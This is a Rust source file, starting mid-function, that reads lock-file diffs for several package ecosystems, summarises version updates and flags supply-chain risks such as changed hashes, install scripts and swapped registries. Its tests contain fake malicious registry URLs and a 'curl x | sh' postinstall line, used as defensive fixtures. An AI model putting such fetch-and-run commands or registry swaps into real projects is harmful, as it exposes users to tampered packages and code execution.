            let entry = &mut parsed.entries[at];
            entry.changed |= changed;
            if !st.list.is_empty() {
                if closing(text) {
                    st.list.clear();
                } else if changed
                    && (st.list.ends_with("ependencies") || st.list == "requires-dist")
                    && let Some(name) = quoted(re!(r#""([^"\s]+)"#))
                {
                    entry.dependencies.push(name);
                }
                continue;
            }
            if let Some((key, _)) = opens {
                st.list.clone_from(key);
            }
            if st.table != "package" {
                // Inside one of the package's own tables: Poetry's source.
                if st.table == "package.source"
                    && let Some((key, value)) = &pair
                {
                    let value = unquote(value);
                    match (key.as_str(), &mut entry.source) {
                        ("type", source) => {
                            let origin = match value {
                                "git" => Origin::Git,
                                "url" => Origin::Url,
                                "legacy" => Origin::Registry,
                                _ => Origin::Path,
                            };
                            *source = Some((Source::new(origin, value), changed));
                        }
                        ("url", Some((source, was))) => {
                            source.text = value.to_owned();
                            *was |= changed;
                        }
                        _ => {}
                    }
                }
                continue;
            }
            let Some((key, value)) = pair
                .as_ref()
                .filter(|(key, _)| format.fields().contains(&key.as_str()))
            else {
                if changed {
                    return None;
                }
                continue;
            };
            match key.as_str() {
                "name" => entry.name = Some(unquote(value).to_owned()),
                "version" => entry.version = Some(unquote(value).to_owned()),
                "checksum" => entry.hash = Some((unquote(value).to_owned(), changed)),
                "source" => {
                    entry.project = re!(r#"\{\s*(?:editable|virtual)\s*=\s*"\."#).is_match(value);
                    entry.source = format.source(value).map(|s| (s, changed));
                }
                _ => {}
            }
        }
    }
    // A changed file whose package is out of view can be told only when the other side has it too, with another hash.
    let lone = |a: &&Artifact| a.changed && a.entry.is_none();
    let told = |a: &Artifact| {
        let other = |b: &&Artifact| b.side != a.side && b.key == a.key;
        parsed.artifacts.iter().filter(lone).any(|b| other(&b))
    };
    if !parsed.artifacts.iter().filter(lone).all(told) {
        return None;
    }
    Some(parsed.with_direct())
}

// ── Go: go.sum ──────────────────────────────────────────────────────────────

/// Each line is its own entry, with the hash of the module or of its go.mod.
fn read_go_sum(rows: &[Row]) -> Option<Parsed> {
    let mut parsed = Parsed::default();
    for row in rows {
        let Some(c) = re!(r"^(\S+) (v[^\s/]+)(/go\.mod)? (h1:\S+)$").captures(&row.text) else {
            if row.changed {
                return None;
            }
            continue;
        };
        for &side in row.sides {
            let entry = parsed.add(side, Some(c[1].to_owned()), row);
            parsed.entries[entry].version = Some(c[2].to_owned());
            parsed.artifacts.push(Artifact {
                side,
                key: format!("{} {}{}", &c[1], &c[2], c.get(3).map_or("", |m| m.as_str())),
                hash: c[4].to_owned(),
                host: None,
                changed: row.changed,
                entry: None,
            });
        }
    }
    Some(parsed)
}

// ── The summary ─────────────────────────────────────────────────────────────

/// Python compares package and file names in lowercase, with runs of `-`, `_` and `.` the same (PEP 503).
fn pep503(text: &str) -> String {
    re!(r"[-_.]+")
        .replace_all(&text.to_lowercase(), "-")
        .into_owned()
}

/// Versions in the order first seen.
fn versions<'a>(entries: &[&'a Entry]) -> Vec<&'a str> {
    let mut seen = Vec::new();
    for version in entries.iter().filter_map(|e| e.version.as_deref()) {
        if !seen.contains(&version) {
            seen.push(version);
        }
    }
    seen
}

/// What changed about where one package comes from and what it runs.
fn package_risks(risks: &mut Risks, name: &str, before: &[&Entry], after: &[&Entry]) {
    let registries: HashSet<String> = before
        .iter()
        .filter_map(|e| e.source.as_ref())
        .filter(|(s, _)| s.origin == Origin::Registry)
        .map(|(s, _)| s.registry())
        .collect();
    for entry in after {
        let what = format!("{name} {}", entry.version.as_deref().unwrap_or_default());
        let what = what.trim_end();
        let same = |e: &&&Entry| e.version == entry.version && e.hash.is_some();
        if let Some((hash, now)) = &entry.hash
            && let Some((old, was)) = before.iter().find(same).and_then(|e| e.hash.as_ref())
            && old != hash
            && (*now || *was)
        {
            risks.0.push((
                RiskKind::Integrity,
                format!("Hash changed for the same version: {what}"),
            ));
        }
        // The same entry, or one written anew: another copy's hash may only be out of view.
        let lost = |e: &&Entry| {
            e.version == entry.version
                && e.hash.as_ref().is_some_and(|(_, was)| *was)
                && (e.at == entry.at || entry.header_changed)
        };
        if entry.hash.is_none() && before.iter().any(lost) {
            risks
                .0
                .push((RiskKind::Integrity, format!("Hash removed: {what}")));
        }
        if entry.script.is_some_and(|now| now || entry.header_changed)
            && !before.iter().any(|e| e.script.is_some())
        {
            risks
                .0
                .push((RiskKind::InstallScript, format!("Install script: {what}")));
        }
        let Some((source, _)) = entry
            .source
            .as_ref()
            .filter(|(_, now)| *now || entry.header_changed)
        else {
            continue;
        };
        risks.outside(source, what);
        if source.origin != Origin::Registry {
            continue;
        }
        if let Some(other) = source.installs(name) {
            risks.alias(name, &other);
        }
        let registry = source.registry();
        // With the old source out of view, only the ecosystem's own registry goes without a word.
        if if registries.is_empty() {
            !REGISTRIES.contains(&registry.as_str()) && !registry.starts_with("workspace:")
        } else {
            !registries.contains(&registry)
        } {
            let word = if before.is_empty() { "New" } else { "Changed" };
            risks.0.push((
                RiskKind::Source,
                format!("{word} source: {what} from {}", source.place()),
            ));
        }
    }
    // Cargo writes no source for a crate in a folder, so a registry crate turned into one only loses its line.
    let gone = |from: &[&Entry], to: &[&Entry]| {
        from.iter()
            .any(|e| e.source.as_ref().is_some_and(|(_, changed)| *changed))
            && !to.is_empty()
            && to.iter().all(|e| e.sourceless)
    };
    if gone(before, after) {
        risks.0.push((
            RiskKind::Path,
            format!("Source removed (now a folder?): {name}"),
        ));
    } else if gone(after, before) {
        risks
            .0
            .push((RiskKind::Source, format!("Source added: {name}")));
    }
}

/// What changed about packages' files and Go's module hashes. None when a changed file's package can't be told.
fn artifact_risks(parsed: &Parsed, risks: &mut Risks) -> Option<()> {
    let old: HashMap<&str, &Artifact> = parsed
        .artifacts
        .iter()
        .filter(|a| a.side == Side::Before)
        .map(|a| (a.key.as_str(), a))
        .collect();
    let hosts: HashSet<&str> = old.values().filter_map(|a| a.host.as_deref()).collect();
    let versions: HashSet<_> = parsed
        .entries
        .iter()
        .filter(|e| e.side == Side::Before)
        .map(|e| (&e.name, &e.version))
        .collect();
    // A file without its hash is no artifact, so losing either looks the same.
    let new: HashSet<&str> = parsed
        .artifacts
        .iter()
        .filter(|a| a.side == Side::After)
        .map(|a| a.key.as_str())
        .collect();
    for artifact in parsed.artifacts.iter().filter(|a| a.side == Side::Before) {
        let Some(entry) = artifact
            .entry
            .filter(|_| artifact.changed && !new.contains(artifact.key.as_str()))
            .map(|at| &parsed.entries[at])
        else {
            continue;
        };
        let stays = |e: &Entry| {
            e.side == Side::After && (&e.name, &e.version) == (&entry.name, &entry.version)
        };
        if parsed.entries.iter().any(stays) {
            risks.0.push((
                RiskKind::Integrity,
                format!("File or its hash removed: {}", artifact.file()),
            ));
        }
    }
    for artifact in parsed.artifacts.iter().filter(|a| a.side == Side::After) {
        let file = artifact.file();
        let rehashed = old
            .get(artifact.key.as_str())
            .is_some_and(|o| o.hash != artifact.hash && (o.changed || artifact.changed));
        if rehashed {
            risks.0.push((
                RiskKind::Integrity,
                format!("Hash changed for the same version: {file}"),
            ));
        }
        let Some(entry) = artifact
            .entry
            .filter(|_| artifact.changed)
            .map(|at| &parsed.entries[at])
        else {
            continue;
        };
        let (name, version) = (entry.name.as_deref()?, entry.version.as_deref()?);
        // The file must be its package's, at its version.
        let (own, is) = (pep503(&format!("{name}-{version}")), pep503(file));
        if is != own && !is.starts_with(&format!("{own}-")) {
            risks.alias(&format!("{name} {version}"), file);
        } else if !rehashed && versions.contains(&(&entry.name, &entry.version)) {
            risks.0.push((
                RiskKind::Integrity,
                format!("File changed for the same version: {name} {version}"),
            ));
        }
        if let Some(from) = artifact
            .host
            .as_deref()
            .filter(|h| !FILE_HOSTS.contains(h) && !hosts.contains(h))
        {
            risks.0.push((
                RiskKind::Source,
                format!("New source: {name} {version} from {from}"),
            ));
        }
    }
    Some(())
}

fn summarize(mut parsed: Parsed) -> Option<LockSummary> {
    let mut risks = std::mem::take(&mut parsed.risks);
    // A changed package whose name or version the patch doesn't show can't be told.
    if parsed
        .entries
        .iter()
        .any(|e| !e.project && e.changed && (e.name.is_none() || e.version.is_none()))
    {
        return None;
    }
    let mut packages: HashMap<&str, [Vec<&Entry>; 2]> = HashMap::new();
    let mut changed: BTreeSet<&str> = BTreeSet::new();
    for entry in parsed.entries.iter().filter(|e| !e.project) {
        let Some(name) = entry.name.as_deref() else {
            continue;
        };
        packages.entry(name).or_default()[entry.side as usize].push(entry);
        if entry.changed {
            changed.insert(name);
        }
    }
    let (mut updated, mut added, mut removed) = (Vec::new(), Vec::new(), Vec::new());
    for name in changed {
        let [before, after] = &packages[name];
        let (old, new) = (versions(before), versions(after));
        let from: Vec<&str> = old.iter().filter(|v| !new.contains(v)).copied().collect();
        let to: Vec<&str> = new.iter().filter(|v| !old.contains(v)).copied().collect();
        let (from, to) = (from.join(", "), to.join(", "));
        // One more version beside the old one is new, not an update; and so for one that goes.
        match (from.is_empty(), to.is_empty()) {
            _ if before.is_empty() => added.push(name.to_owned()),
            _ if after.is_empty() => removed.push(name.to_owned()),
            (false, false) => updated.push((name, from, to)),
            (true, false) => added.push(format!("{name} {to}")),
            (false, true) => removed.push(format!("{name} {from}")),
            (true, true) => {}
        }
        package_risks(&mut risks, name, before, after);
    }
    artifact_risks(&parsed, &mut risks)?;

    // The project's own dependencies first.
    updated.sort_by_key(|(name, ..)| !parsed.direct.contains(*name));
    let mut parts = Vec::new();
    if let Some((name, from, to)) = updated.first() {
        parts.push(format!("{name} {from} → {to}"));
    }
    match updated.len() {
        0 | 1 => {}
        2 => parts.push("1 other updated".into()),
        n => parts.push(format!("{} others updated", n - 1)),
    }
    let named = |names: &[String]| {
        let more = if names.len() > 3 { "…" } else { "" };
        format!("{}{more}", names[..names.len().min(3)].join(", "))
    };
    match added.len() {
        0 => {}
        1 => parts.push(format!("1 new package: {}", added[0])),
        n => parts.push(format!("{n} new packages: {}", named(&added))),
    }
    if !removed.is_empty() {
        parts.push(format!("{} removed: {}", removed.len(), named(&removed)));
    }
    if parts.is_empty() {
        parts.push("No package versions changed".into());
    }
    risks.0.sort_by_key(|(kind, _)| *kind);
    let mut seen = HashSet::new();
    let mut risks: Vec<String> = risks
        .0
        .into_iter()
        .map(|(_, label)| label)
        .filter(|label| seen.insert(label.clone()))
        .collect();
    if risks.len() > NAMED {
        let more = risks.len() - NAMED;
        risks.truncate(NAMED);
        risks.push(format!("{more} more to check"));
    }
    Some(LockSummary {
        line: parts.join(" · "),
        risks,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn lock_files_are_known_by_name_and_their_manifests_are_not() {
        for p in [
            "Cargo.lock",
            "ui/package-lock.json",
            "yarn.lock",
            "pnpm-lock.yaml",
            "bun.lockb",
            "go.sum",
            "a/flake.lock",
            "gradle.lockfile",
            "a/packages.lock.json",
        ] {
            assert!(is_lock_file(p), "{p}");
        }
        for p in [
            "Cargo.toml",
            "package.json",
            "src/lock.ts",
            "go.mod",
            "docs/locking.md",
        ] {
            assert!(!is_lock_file(p), "{p}");
        }
    }

    /// Git's patch of two texts, three lines of context.
    fn patch(before: &str, after: &str) -> String {
        similar::TextDiff::from_lines(before, after)
            .unified_diff()
            .context_radius(3)
            .to_string()
    }
    fn read(path: &str, before: &str, after: &str) -> Option<LockSummary> {
        lock_summary(path, &patch(before, after))
    }
    /// The line, and that nothing needs a look.
    fn plain(path: &str, before: &str, after: &str) -> String {
        let s = read(path, before, after).expect("read whole");
        assert!(s.risks.is_empty(), "{s:?}");
        s.line
    }
    #[track_caller]
    fn risk(path: &str, before: &str, after: &str, risk: &str) {
        let s = read(path, before, after).expect("read whole");
        assert!(s.risks.iter().any(|r| r == risk), "{s:?}");
    }

    // ── npm ──

    fn npm(name: &str, version: &str) -> String {
        format!(
            "    \"node_modules/{name}\": {{\n      \"version\": \"{version}\",\n      \"resolved\": \"https://registry.npmjs.org/{name}/-/{name}-{version}.tgz\",\n      \"integrity\": \"sha512-{name}{version}\",\n      \"license\": \"MIT\",\n      \"engines\": {{\n        \"node\": \">=6\"\n      }}\n    }}"
        )
    }
    fn npm_lock(react: &str, packages: &[String]) -> String {
        format!(
            "{{\n  \"name\": \"app\",\n  \"lockfileVersion\": 3,\n  \"requires\": true,\n  \"packages\": {{\n    \"\": {{\n      \"name\": \"app\",\n      \"dependencies\": {{\n        \"react\": \"^{react}\"\n      }}\n    }},\n{}\n  }}\n}}\n",
            packages.join(",\n")
        )
    }

    #[test]
    fn npm_says_what_was_updated_added_and_removed() {
        let old = ["envify", "js-tokens", "react", "scheduler"].map(|n| npm(n, "1.0.0"));
        let mut new = vec![npm("envify", "1.0.1"), npm("js-tokens", "1.0.2")];
        new.extend([npm("left-pad", "1.3.0"), npm("react", "1.2.0")]);
        new.push(npm("scheduler", "1.0.4"));
        // The project's own dependency leads, though its name is not the first.
        assert_eq!(
            plain(
                "web/package-lock.json",
                &npm_lock("1.0.0", &old),
                &npm_lock("1.2.0", &new)
            ),
            "react 1.0.0 → 1.2.0 · 3 others updated · 1 new package: left-pad"
        );
        // The file itself is new.
        assert_eq!(
            plain("package-lock.json", "", &npm_lock("1.0.0", &old[2..])),
            "2 new packages: react, scheduler"
        );
        assert_eq!(
            plain(
                "package-lock.json",
                &npm_lock("1.0.0", &old),
                &npm_lock("1.0.0", &old[1..])
            ),
            "1 removed: envify"
        );
    }

    #[test]
    fn npm_is_read_with_any_indent() {
        let old = npm_lock("1.0.0", &[npm("react", "1.0.0")]);
        let new = npm_lock("1.0.0", &[npm("react", "1.1.0")]);
        for step in ["\t", "    "] {
            let indented = |text: &str| -> String {
                let line = |l: &str| {
                    let depth = (l.len() - l.trim_start().len()) / 2;
                    format!("{}{}\n", step.repeat(depth), l.trim_start())
                };
                text.lines().map(line).collect()
            };
            assert_eq!(
                plain("package-lock.json", &indented(&old), &indented(&new)),
                "react 1.0.0 → 1.1.0"
            );
        }
    }

    #[test]
    fn npm_names_what_to_look_at() {
        let old = npm_lock("1.0.0", &[npm("react", "1.0.0")]);
        let to = |from: &str, to: &str| {
            assert!(old.contains(from));
            old.replace(from, to)
        };
        let path = "package-lock.json";
        let hash = to("sha512-react1.0.0", "sha512-OTHER");
        risk(
            path,
            &old,
            &hash,
            "Hash changed for the same version: react 1.0.0",
        );
        assert_eq!(
            read(path, &old, &hash).unwrap().line,
            "No package versions changed"
        );
        let evil = to("https://registry.npmjs.org", "https://npm.evil.example");
        risk(
            path,
            &old,
            &evil,
            "Changed source: react 1.0.0 from npm.evil.example",
        );
        let script = npm("react", "1.1.0").replace(
            "      \"license\"",
            "      \"hasInstallScript\": true,\n      \"license\"",
        );
        let script = npm_lock("1.0.0", &[script]);
        risk(path, &old, &script, "Install script: react 1.1.0");
        let tarball = "https://registry.npmjs.org/react/-/react-1.0.0.tgz";
        risk(
            path,
            &old,
            &to(tarball, "git+https://github.com/x/react.git#abc"),
            "Git package: react 1.0.0",
        );
        risk(
            path,
            &old,
            &to(tarball, "https://x.example/r.tgz"),
            "URL package: react 1.0.0 from x.example",
        );
        risk(
            path,
            &old,
            &to(tarball, "file:../react"),
            "Folder or patched package: react 1.0.0",
        );
        risk(
            path,
            &old,
            &to(tarball, "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz"),
            "Another package: react installs evil",
        );
        // New, and from somewhere else.
        let new = npm("left-pad", "1.0.0").replace("registry.npmjs.org", "npm.evil.example");
        risk(
            path,
            &old,
            &npm_lock("1.0.0", &[new, npm("react", "1.0.0")]),
            "New source: left-pad 1.0.0 from npm.evil.example",
        );
    }

    #[test]
    fn a_removed_hash_is_named_in_every_format() {
        let removed = |path: &str, old: &str, line: &str, what: &str| {
            assert_eq!(old.matches(line).count(), 1, "{path}");
            let s = read(path, old, &old.replace(line, "")).expect("read whole");
            assert_eq!(s.line, "No package versions changed", "{path}");
            assert_eq!(s.risks, [format!("Hash removed: {what}")], "{path}");
        };
        let npm_old = npm_lock("1.0.0", &[npm("react", "1.0.0")]);
        let line = "      \"integrity\": \"sha512-react1.0.0\",\n";
        removed("package-lock.json", &npm_old, line, "react 1.0.0");
        let line = "integrity: sha512-r18.2.0";
        removed("pnpm-lock.yaml", &pnpm("18.2.0"), line, "react 18.2.0");
        let line = "  integrity sha512-lo4.17.20\n";
        removed(
            "yarn.lock",
            &yarn_classic("4.17.20"),
            line,
            "lodash 4.17.20",
        );
        let line = "  checksum: 10c0/lo4.17.20\n";
        removed("yarn.lock", &yarn_berry("4.17.20"), line, "lodash 4.17.20");
        let line = "checksum = \"canyhow1.0.80\"\n";
        removed(
            "Cargo.lock",
            &krate("anyhow", "1.0.80"),
            line,
            "anyhow 1.0.80",
        );

        // The entry's first line changed with it.
        let old = yarn_classic("4.17.20");
        let new = old
            .replace("lodash@^4.17.0, lodash@^4.17.1:", "lodash@^4.17.0:")
            .replace("  integrity sha512-lo4.17.20\n", "");
        risk("yarn.lock", &old, &new, "Hash removed: lodash 4.17.20");

        // A file of the package, or only its hash. With the package's name out of view, as Poetry's always is, there
        // is no summary, so nothing says that no version changed.
        let (uv, poetry) = (uv("typing_ext", "4.3.0"), poetry("4.3.0"));
        let line = |text: &str, part: &str| {
            let line = text.lines().find(|l| l.contains(part)).unwrap();
            format!("{line}\n")
        };
        let named = "File or its hash removed: typing_ext-4.3.0.tar.gz";
        for (path, old, gone, risk) in [
            ("uv.lock", &uv, line(&uv, "sdist"), Some(named)),
            (
                "uv.lock",
                &uv,
                ", hash = \"sha256:4.3.0s\"".into(),
                Some(named),
            ),
            ("uv.lock", &uv, line(&uv, ".whl"), None),
            ("poetry.lock", &poetry, line(&poetry, "{file"), None),
            (
                "poetry.lock",
                &poetry,
                ", hash = \"sha256:4.3.0\"".into(),
                None,
            ),
        ] {
            assert_eq!(old.matches(&gone).count(), 1, "{gone}");
            let risks = read(path, old, &old.replace(&gone, "")).map(|s| s.risks);
            assert_eq!(risks, risk.map(|r| vec![r.to_owned()]), "{gone}");
        }
    }

    #[test]
    fn a_hash_out_of_view_is_not_removed() {
        // One copy of a package goes; the hash of the one that stays is a line below what the patch shows.
        let copy = "      \"version\": \"1.0.0\",\n      \"resolved\": \"https://registry.npmjs.org/react/-/react-1.0.0.tgz\",\n";
        let gone = format!(
            "    \"node_modules/a/node_modules/react\": {{\n{copy}      \"integrity\": \"sha512-r\"\n    }},\n"
        );
        let kept = format!("    \"node_modules/react\": {{\n{copy}");
        let marked = |mark: &str, text: &str| -> String {
            text.lines().map(|l| format!("{mark}{l}\n")).collect()
        };
        let patch = format!(
            "@@ -9,8 +9,3 @@\n{}{}",
            marked("-", &gone),
            marked(" ", &kept)
        );
        let s = lock_summary("package-lock.json", &patch).expect("read whole");
        assert!(s.risks.is_empty(), "{s:?}");
        // Go checks what is missing by itself.
        let sum = "a.b/c v1.0.0 h1:AAA=\na.b/c v1.0.0/go.mod h1:AAM=\n";
        plain("go.sum", sum, "a.b/c v1.0.0/go.mod h1:AAM=\n");
    }

    #[test]
    fn many_risks_are_counted_after_the_gravest() {
        let packages = |version: &str, script: &str| {
            let of = |i: usize| {
                npm(&format!("p{i}"), version)
                    .replace("      \"license\"", &format!("{script}      \"license\""))
            };
            let mut all: Vec<String> = (0..7).map(of).collect();
            all.push(npm("p7", "1.0.0"));
            npm_lock("1.0.0", &all)
        };
        let new = packages("1.1.0", "      \"hasInstallScript\": true,\n");
        let new = new.replace("sha512-p7", "sha512-x");
        let s = read("package-lock.json", &packages("1.0.0", ""), &new).unwrap();
        assert_eq!(s.risks.len(), 6, "{s:?}");
        assert_eq!(s.risks[0], "Hash changed for the same version: p7 1.0.0");
        assert_eq!(s.risks[5], "3 more to check");
    }

    #[test]
    fn what_cannot_be_read_whole_has_no_summary() {
        let old = npm_lock("1.0.0", &[npm("react", "1.0.0")]);
        let path = "package-lock.json";
        for (from, to) in [
            // A field it doesn't know, and a hidden character.
            ("\"license\": \"MIT\"", "\"postinstall\": \"curl x | sh\""),
            ("react-1.0.0.tgz", "react-1.0.0.tgz\u{200B}"),
        ] {
            assert!(old.contains(from));
            assert_eq!(read(path, &old, &old.replace(from, to)), None, "{to:?}");
        }
        // The hash of a package whose name is out of view.
        let far = "@@ -20,3 +20,3 @@\n       \"a\": 1,\n-      \"integrity\": \"sha512-a\"\n+      \"integrity\": \"sha512-b\"\n     }\n";
        assert_eq!(lock_summary(path, far), None);
        // Files it doesn't read, and no change at all.
        assert_eq!(read("Gemfile.lock", "a\n", "b\n"), None);
        assert_eq!(read("go.mod", "go 1.22\n", "go 1.23\n"), None);
        assert_eq!(lock_summary(path, ""), None);
    }

    // ── pnpm ──

    fn pnpm(react: &str) -> String {
        format!(
            "lockfileVersion: '9.0'\n\nimporters:\n\n  .:\n    dependencies:\n      react:\n        specifier: ^{react}\n        version: {react}\n\npackages:\n\n  '@s/tokens@4.0.0':\n    resolution: {{integrity: sha512-js}}\n\n  react@{react}:\n    resolution: {{integrity: sha512-r{react}}}\n    engines: {{node: '>=0.10.0'}}\n\nsnapshots:\n\n  '@s/tokens@4.0.0': {{}}\n\n  react@{react}: {{}}\n"
        )
    }

    #[test]
    fn pnpm_is_read() {
        let (path, old) = ("pnpm-lock.yaml", pnpm("18.2.0"));
        assert_eq!(plain(path, &old, &pnpm("18.3.1")), "react 18.2.0 → 18.3.1");
        let hash = old.replace("sha512-r18.2.0", "sha512-OTHER");
        risk(
            path,
            &old,
            &hash,
            "Hash changed for the same version: react 18.2.0",
        );
        let tarball = old.replace(
            "{integrity: sha512-r18.2.0}",
            "{tarball: https://evil.example/r.tgz}",
        );
        risk(
            path,
            &old,
            &tarball,
            "URL package: react 18.2.0 from evil.example",
        );
        let linked = old.replace("        version: 18.2.0", "        version: link:../react");
        risk(path, &old, &linked, "Folder or patched package: react");
        let added = old.replace("\nsnapshots:", "\n  x@1.0.0:\n    resolution: {integrity: sha512-x}\n    requiresBuild: true\n\nsnapshots:");
        risk(path, &old, &added, "Install script: x 1.0.0");
        assert_eq!(read(path, &old, &added).unwrap().line, "1 new package: x");
        let alias = old.replace("version: 18.2.0", "version: evil@18.2.0");
        risk(path, &old, &alias, "Another package: react installs evil");
        assert_eq!(
            read(path, &old, &old.replace("    engines:", "    sources:")),
            None
        );
    }

    // ── Yarn ──

    fn yarn_classic(version: &str) -> String {
        format!(
            "# yarn lockfile v1\n\n\n\"@s/a@^4.0.0\":\n  version \"4.0.0\"\n  integrity sha512-a\n\nlodash@^4.17.0, lodash@^4.17.1:\n  version \"{version}\"\n  resolved \"https://registry.yarnpkg.com/lodash/-/lodash-{version}.tgz#abc\"\n  integrity sha512-lo{version}\n  dependencies:\n    \"@s/a\" \"^3.0.0 || ^4.0.0\"\n"
        )
    }
    fn yarn_berry(version: &str) -> String {
        format!(
            "__metadata:\n  version: 8\n\n\"app@workspace:.\":\n  version: 0.0.0-use.local\n  resolution: \"app@workspace:.\"\n  dependencies:\n    lodash: \"npm:^4.17.0\"\n  linkType: soft\n\n\"lodash@npm:^4.17.0\":\n  version: {version}\n  resolution: \"lodash@npm:{version}\"\n  checksum: 10c0/lo{version}\n  linkType: hard\n"
        )
    }

    #[test]
    fn both_yarns_are_read() {
        let path = "yarn.lock";
        for (old, new) in [
            (yarn_classic("4.17.20"), yarn_classic("4.17.21")),
            (yarn_berry("4.17.20"), yarn_berry("4.17.21")),
        ] {
            assert_eq!(plain(path, &old, &new), "lodash 4.17.20 → 4.17.21");
            let hash = old.replace("lo4.17.20", "OTHER");
            risk(
                path,
                &old,
                &hash,
                "Hash changed for the same version: lodash 4.17.20",
            );
        }
        let (old, berry) = (yarn_classic("4.17.21"), yarn_berry("4.17.21"));
        let swapped = old.replace("registry.yarnpkg.com", "evil.example");
        risk(
            path,
            &old,
            &swapped,
            "Changed source: lodash 4.17.21 from evil.example",
        );
        let git = old.replace("\"^3.0.0 || ^4.0.0\"", "\"github:x/a\"");
        risk(path, &old, &git, "Git package: @s/a");
        let patched = berry.replace(
            "lodash@npm:4.17.21",
            "lodash@patch:lodash@npm%3A4.17.21#~/x.patch",
        );
        risk(
            path,
            &berry,
            &patched,
            "Folder or patched package: lodash 4.17.21",
        );
        let other = berry.replace("\"lodash@npm:4.17.21", "\"evil@npm:4.17.21");
        risk(
            path,
            &berry,
            &other,
            "Another package: lodash installs evil",
        );
    }

    // ── Cargo ──

    const CRATES: &str = "registry+https://github.com/rust-lang/crates.io-index";
    fn krate(name: &str, version: &str) -> String {
        format!(
            "[[package]]\nname = \"{name}\"\nversion = \"{version}\"\nsource = \"{CRATES}\"\nchecksum = \"c{name}{version}\"\ndependencies = [\n \"memchr\",\n]\n"
        )
    }

    #[test]
    fn cargo_is_read() {
        let lock = |crates: &[String]| format!("version = 4\n\n{}", crates.join("\n"));
        let path = "Cargo.lock";
        let old = lock(&[krate("anyhow", "1.0.80"), krate("serde", "1.0.196")]);
        let new = lock(&[
            krate("anyhow", "1.0.81"),
            krate("evil", "0.1.0"),
            krate("serde", "1.0.197"),
        ]);
        assert_eq!(
            plain(path, &old, &new),
            "anyhow 1.0.80 → 1.0.81 · 1 other updated · 1 new package: evil"
        );
        // A second version beside the first is new, and its source is no news.
        let second = lock(&[
            krate("anyhow", "0.9.0"),
            krate("anyhow", "1.0.80"),
            krate("serde", "1.0.196"),
        ]);
        assert_eq!(plain(path, &old, &second), "1 new package: anyhow 0.9.0");
        assert_eq!(plain(path, &second, &old), "1 removed: anyhow 0.9.0");
        let hash = old.replace("canyhow1.0.80", "OTHER");
        risk(
            path,
            &old,
            &hash,
            "Hash changed for the same version: anyhow 1.0.80",
        );
        // Another index on the same host is another source.
        let index = old.replacen(CRATES, "registry+https://github.com/attacker/index", 1);
        risk(
            path,
            &old,
            &index,
            "Changed source: anyhow 1.0.80 from https://github.com/attacker/index",
        );
        let git = old.replacen(CRATES, "git+https://github.com/x/anyhow?branch=main#abc", 1);
        risk(path, &old, &git, "Git package: anyhow 1.0.80");
        let folder = old.replacen(
            &format!("source = \"{CRATES}\"\nchecksum = \"canyhow1.0.80\"\n"),
            "",
            1,
        );
        risk(
            path,
            &old,
            &folder,
            "Source removed (now a folder?): anyhow",
        );
    }

    // ── Go ──

    #[test]
    fn go_sum_is_read() {
        let old = "github.com/a/b v1.0.0 h1:AAA=\ngithub.com/a/b v1.0.0/go.mod h1:AAM=\ngolang.org/x/net v0.17.0 h1:NNN=\ngolang.org/x/net v0.17.0/go.mod h1:NNM=\n";
        let new = old.replace("v0.17.0", "v0.23.0").replace("h1:NN", "h1:XX");
        assert_eq!(
            plain("go.sum", old, &new),
            "golang.org/x/net v0.17.0 → v0.23.0"
        );
        risk(
            "go.sum",
            old,
            &old.replace("h1:AAA=", "h1:EVIL="),
            "Hash changed for the same version: github.com/a/b v1.0.0",
        );
    }

    // ── uv and Poetry ──

    fn uv(name: &str, version: &str) -> String {
        format!(
            "version = 1\nrequires-python = \">=3.9\"\n\n[[package]]\nname = \"{name}\"\nversion = \"{version}\"\nsource = {{ registry = \"https://pypi.org/simple\" }}\nsdist = {{ url = \"https://files.pythonhosted.org/aa/{name}-{version}.tar.gz\", hash = \"sha256:{version}s\", size = 100 }}\nwheels = [\n    {{ url = \"https://files.pythonhosted.org/bb/{name}-{version}-py3-none-any.whl\", hash = \"sha256:{version}w\", size = 90 }},\n]\n"
        )
    }
    fn poetry(version: &str) -> String {
        format!(
            "[[package]]\nname = \"anyio\"\nversion = \"{version}\"\ndescription = \"Async\"\noptional = false\npython-versions = \">=3.8\"\nfiles = [\n    {{file = \"anyio-{version}.tar.gz\", hash = \"sha256:{version}\"}},\n]\n\n[metadata]\nlock-version = \"2.0\"\ncontent-hash = \"h{version}\"\n"
        )
    }

    #[test]
    fn uv_and_poetry_are_read() {
        let old = uv("typing_ext", "4.3.0");
        assert_eq!(
            plain("uv.lock", &old, &uv("typing_ext", "4.4.0")),
            "typing_ext 4.3.0 → 4.4.0"
        );
        risk(
            "uv.lock",
            &old,
            &old.replace("4.3.0s", "OTHER"),
            "Hash changed for the same version: typing_ext-4.3.0.tar.gz",
        );
        let evil = old.replace("aa/typing_ext-4.3.0", "aa/evil-4.3.0");
        risk(
            "uv.lock",
            &old,
            &evil,
            "Another package: typing_ext 4.3.0 installs evil-4.3.0.tar.gz",
        );
        let moved = uv("typing_ext", "4.4.0").replace("files.pythonhosted.org/bb", "github.com/x");
        risk(
            "uv.lock",
            &old,
            &moved,
            "New source: typing_ext 4.4.0 from github.com",
        );
        let index = old.replace("pypi.org/simple", "evil.example/simple");
        risk(
            "uv.lock",
            &old,
            &index,
            "Changed source: typing_ext 4.3.0 from evil.example",
        );

        let old = poetry("4.3.0");
        assert_eq!(
            plain("poetry.lock", &old, &poetry("4.4.0")),
            "anyio 4.3.0 → 4.4.0"
        );
        risk(
            "poetry.lock",
            &old,
            &old.replace("sha256:4.3.0", "sha256:x"),
            "Hash changed for the same version: anyio-4.3.0.tar.gz",
        );
        // Another file in its place, with the package out of view, can't be told.
        let evil = old.replace("anyio-4.3.0.tar.gz", "evil-4.3.0.tar.gz");
        assert_eq!(read("poetry.lock", &old, &evil), None);
        let git = "\n[package.source]\ntype = \"git\"\nurl = \"https://github.com/x/anyio.git\"\n\n[metadata]";
        let new = old
            .replace("optional = false\n", "")
            .replace("\n[metadata]", git);
        risk("poetry.lock", &old, &new, "Git package: anyio 4.3.0");
    }
}
